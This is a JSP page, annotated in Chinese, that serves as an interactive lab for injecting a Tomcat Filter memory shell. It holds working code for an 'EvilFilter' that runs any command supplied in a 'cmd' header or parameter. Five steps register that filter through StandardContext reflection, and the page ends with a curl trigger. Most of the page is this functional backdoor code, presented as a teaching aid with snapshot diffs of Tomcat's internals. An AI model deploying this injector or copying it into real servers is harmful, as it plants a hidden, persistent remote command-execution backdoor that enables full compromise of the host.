<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.*" %>
<%@ page import="java.util.*" %>
<%@ page import="java.io.*" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.*" %>
<%@ page import="org.apache.catalina.*" %>
<%@ page import="org.apache.catalina.core.*" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ include file="_introspect.jspf" %>
<%!
    // 恶意 Filter
    public class EvilFilter implements Filter {
        public void init(FilterConfig c) {}
        public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain)
                throws IOException, ServletException {
            HttpServletRequest h = (HttpServletRequest) req;
            String cmd = h.getHeader("cmd");
            if (cmd == null) cmd = h.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuilder sb = new StringBuilder(); String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                resp.getWriter().write("<pre>" + sb + "</pre>");
                return;
            }
            chain.doFilter(req, resp);
        }
        public void destroy() {}
    }
%>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>Filter 内存马 · 解剖式注入台</title>
<style>
  body{background:#0b0f14;color:#e8f0f8;font-family:Consolas,Menlo,"Microsoft YaHei",monospace;padding:28px;line-height:1.55;font-size:17px}
  h1{color:#4dd0e1;font-size:30px}
  h2{color:#ffb74d;border-left:5px solid #ffb74d;padding-left:14px;margin-top:32px;font-size:24px}
  .step{background:#161d27;border:1px solid #2f4252;border-radius:10px;padding:18px;margin:14px 0}
  .step.done{border-color:#4caf50}
  .step-btn{background:#1e88e5;color:#fff;border:0;padding:12px 22px;border-radius:6px;cursor:pointer;font-size:17px;margin:6px 6px 0 0;font-weight:bold}
  .step-btn:hover{background:#1976d2}
  .step-btn.snap{background:#8e24aa}
  .step-btn.snap:hover{background:#7b1fa2}
  .explain{color:#b0bec5;font-size:16px;margin-top:12px;border-top:1px dashed #2f4252;padding-top:12px;line-height:1.7}
  .dump{background:#0d1117;border:1px solid #30363d;border-radius:8px;padding:16px;margin-top:12px;white-space:pre-wrap;font-size:16px;color:#8be28b;line-height:1.6}
  .field-name{color:#ff8a65;font-weight:bold;font-size:19px}
  .danger{color:#ff5252;font-size:17px}
  .ok{color:#69f0ae;font-size:17px}
  .new{color:#4caf50;font-weight:bold;background:#0f2916;padding:2px 6px;border-radius:4px}
  .hint{background:#1a120b;border:1px solid #5d4037;border-radius:8px;padding:12px 16px;color:#ffcc80;font-size:16px;margin:12px 0}
</style>
</head>
<body>
<h1>🔬 Filter 内存马 —— 解剖式注入台</h1>
<p>把注入拆成 <b>5 个原子步骤</b>。注入后新增的对象会标 <span class="new">⭐新增</span>，一眼看出内存马往哪塞了东西。</p>

<div class="hint">
  👉 <b>建议先点「📸 记录快照」</b>，把当前状态存下来，然后再逐步注入 —— 这样绿色高亮标注的就是「注入新增的」。
</div>

<%
    String step = request.getParameter("step");
    StandardContext sc = null;
    try {
        sc = getStandardContext(application);
        out.print("<p class='ok'>✓ 已通过反射拿到 StandardContext 对象</p>");
    } catch (Throwable t) {
        out.print("<p class='danger'>✗ 获取 StandardContext 失败: " + t.getMessage() + "</p>");
    }

    Map<String, Set<String>> snap = getSnapshot(application);
    boolean hasSnap = (snap != null);

    if (sc != null && step != null) {
        try {
            if (step.equals("snapshot")) {
                snapshot(application, sc);
                snap = getSnapshot(application);
                hasSnap = true;
                out.print("<h2>📸 快照已记录</h2>");
                out.print("<div class='explain'>已把当前 StandardContext 的字段内容存为「基线」。<br>接下来你注入的任何对象，都会被标为 <span class='new'>⭐新增</span>。</div>");
            }
            else if (step.equals("1")) {
                out.print("<h2>步骤 1 完成：拿到 StandardContext</h2>");
                out.print("<div class='explain'>所有 Tomcat 内存马的「万能第一步」。<br>");
                out.print("<b>ServletContext</b> 是 Tomcat 的 ApplicationContextFacade 包装，<br>");
                out.print("第1层反射拿它的 <b>context</b> → ApplicationContext，<br>");
                out.print("第2层反射拿 ApplicationContext 的 <b>context</b> → StandardContext。<br>");
                out.print("StandardContext 就是整个 Web 应用的「总控室」。</div>");
            }
            else if (step.equals("2")) {
                FilterDef fd = new FilterDef();
                fd.setFilterName("EvilFilter");
                fd.setFilterClass(EvilFilter.class.getName());
                fd.setFilter(new EvilFilter());
                sc.addFilterDef(fd);
                out.print("<h2>步骤 2 完成：创建 FilterDef 塞进 filterDefs</h2>");
                out.print("<div class='explain'>FilterDef = 过滤器的「定义」（名字+类+实例）。<br>");
                out.print("调用了 <b>StandardContext.addFilterDef()</b>。<br>");
                out.print("⚠️ 不先加 FilterDef，后面加 FilterMap 会抛异常。</div>");
            }
            else if (step.equals("3")) {
                FilterMap fm = new FilterMap();
                fm.setFilterName("EvilFilter");
                fm.addURLPattern("/*");
                fm.setDispatcher("REQUEST");
                sc.addFilterMapBefore(fm);
                out.print("<h2>步骤 3 完成：创建 FilterMap 塞进 filterMaps（放最前）</h2>");
                out.print("<div class='explain'>FilterMap =「URL 到 Filter 的映射」，<b>/*</b> 拦截所有请求。<br>");
                out.print("用 <b>addFilterMapBefore()</b> 放在最前面 → 恶意 Filter 最先执行。</div>");
            }
            else if (step.equals("4")) {
                Field cfgField = findField(sc.getClass(), "filterConfigs");
                cfgField.setAccessible(true);
                Map<String, ApplicationFilterConfig> cfgs = (Map<String, ApplicationFilterConfig>) cfgField.get(sc);
                FilterDef fd = sc.findFilterDef("EvilFilter");
                Constructor<ApplicationFilterConfig> ctor =
                    ApplicationFilterConfig.class.getDeclaredConstructor(Context.class, FilterDef.class);
                ctor.setAccessible(true);
                ApplicationFilterConfig afc = ctor.newInstance(sc, fd);
                cfgs.put("EvilFilter", afc);
                out.print("<h2>步骤 4 完成：反射构造 FilterConfig 塞进 filterConfigs</h2>");
                out.print("<div class='explain'>filterConfigs 没有公开 add 方法，要用<b>反射</b>拿 Map 再 put()。<br>");
                out.print("FilterConfig = FilterDef + 运行上下文，是真正被请求链执行的「活」实例。</div>");
            }
            else if (step.equals("5")) {
                out.print("<h2>步骤 5：注入完成 ✅</h2>");
                out.print("<div class='explain'>三个数据结构全部齐全，内存马已生效。<br>");
                out.print("现在用请求头 <b>cmd: whoami</b> 访问任意路径就会命中 EvilFilter.doFilter()。</div>");
            }
        } catch (Throwable t) {
            out.print("<p class='danger'>执行失败: " + t.getMessage() + "</p>");
            t.printStackTrace(new PrintWriter(out));
        }
    }

    if (sc != null) {
%>
<h2>当前 StandardContext 内部结构 <span style="font-size:15px;color:#90a4ae">（<%= hasSnap ? "有快照，⭐=新增" : "未记录快照，可先点📸" %>）</span></h2>

<div class="step">
<div class="field-name">filterDefs —— 过滤器定义</div>
<div class="dump"><%= dumpField(sc, "filterDefs", snap) %></div>
</div>

<div class="step">
<div class="field-name">filterMaps —— URL 映射（有序，决定执行顺序）</div>
<div class="dump"><%= dumpField(sc, "filterMaps", snap) %></div>
</div>

<div class="step">
<div class="field-name">filterConfigs —— 运行实例</div>
<div class="dump"><%= dumpField(sc, "filterConfigs", snap) %></div>
</div>

<div class="step">
<div class="field-name">children —— Servlet/Wrapper</div>
<div class="dump"><%= dumpField(sc, "children", snap) %></div>
</div>

<div class="step">
<div class="field-name">pipeline 的 valves</div>
<div class="dump"><%= dumpField(sc.getPipeline(), "valves", snap) %></div>
</div>
<%
    }
%>

<h2>操作台：按顺序执行</h2>
<div class="step">
  <button class="step-btn snap" onclick="go('snapshot')">📸 记录快照</button>
  <button class="step-btn" onclick="go(1)">① 拿 StandardContext</button>
  <button class="step-btn" onclick="go(2)">② 加 FilterDef</button>
  <button class="step-btn" onclick="go(3)">③ 加 FilterMap</button>
  <button class="step-btn" onclick="go(4)">④ 加 FilterConfig</button>
  <button class="step-btn" onclick="go(5)">⑤ 完成注入</button>
</div>

<script>function go(n){ location.href = "?step=" + n; }</script>

<p style="color:#546e7a;margin-top:30px;font-size:15px">
触发验证：<code>curl -H "cmd: whoami" http://localhost:8888/memshell/index.jsp</code>
</p>
</body>
</html>
